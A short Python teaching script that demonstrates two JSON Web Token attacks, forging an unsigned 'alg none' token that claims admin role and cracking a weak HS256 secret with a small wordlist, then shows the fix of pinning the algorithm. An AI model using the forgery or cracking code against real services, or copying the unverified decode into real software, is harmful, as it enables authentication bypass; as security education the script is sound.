#!/usr/bin/env python3
# JWT attacks and the fix. Needs: pip install pyjwt
import jwt, json, base64, warnings; warnings.filterwarnings("ignore")
print("== alg:none forgery ==")
hdr=base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').rstrip(b'=')
pl=base64.urlsafe_b64encode(b'{"user":"asha","role":"admin"}').rstrip(b'=')
forged=(hdr+b'.'+pl+b'.').decode(); print("forged:", forged)
print("careless server reads:", jwt.decode(forged, algorithms=["none"], options={"verify_signature":False}))
print("\n== weak secret cracked offline ==")
tok=jwt.encode({"user":"asha","role":"user"},"secret123",algorithm="HS256")
for g in ["password","admin","secret123","letmein"]:
    try: jwt.decode(tok,g,algorithms=["HS256"]); print("cracked:",g); break
    except jwt.InvalidSignatureError: pass
print("\n== the fix: pin the algorithm and reject none ==")
try: jwt.decode(forged, "a-long-random-32-byte-key-not-a-word!!", algorithms=["HS256"])
except Exception as e: print("rejected:", type(e).__name__)
